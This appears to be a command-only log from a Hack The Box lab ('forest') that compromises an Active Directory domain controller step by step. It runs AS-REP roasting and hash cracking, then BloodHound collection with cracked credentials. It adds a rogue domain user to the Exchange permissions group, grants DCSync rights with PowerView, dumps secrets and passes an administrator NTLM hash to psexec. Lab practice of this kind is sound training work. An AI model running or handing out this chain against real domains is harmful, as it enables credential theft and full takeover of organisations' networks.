ldapsearch -x -H ldap://<target-ip> -b "DC=htb,DC=local"

impacket-GetNPUsers htb.local/ -dc-ip 10.129.95.210

┌──(prim30p㉿kali)-[~/Desktop/forest]
└─$ impacket-GetNPUsers -no-pass -usersfile users.txt -request -outputfile asreps.txt htb.local/ -dc-ip 10.129.95.210

└─$ hashcat -m 18200 asreps.txt /usr/share/wordlists/rockyou.txt

└─$ bloodhound-python -d htb.local -c all -u svc-alfresco -p s3rvice -ns 10.129.95.210 --zip

net user john abc123! /add /domain
net group "Exchange windows Permissions" john /add
upload Powerview.ps1

*Evil-WinRM* PS C:\Users\svc-alfresco\Documents> 
$pass = convertto-securestring 'abc123!' -asplain -force
*Evil-WinRM* PS C:\Users\svc-alfresco\Documents> 
$cred = new-object system.management.automation.pscredential('htb\john', $pass)
*Evil-WinRM* PS C:\Users\svc-alfresco\Documents> 
Add-ObjectACL -PrincipalIdentity john -Credential $cred -Rights DCSync

impacket-secretsdump local.htb/john@10.129.95.210  
impacket-psexec administrator@10.129.95.210 -hashes aad3b435b51404eeaad3b435b51404ee:32693b11e6aa90eb43d32c72a07ceea6
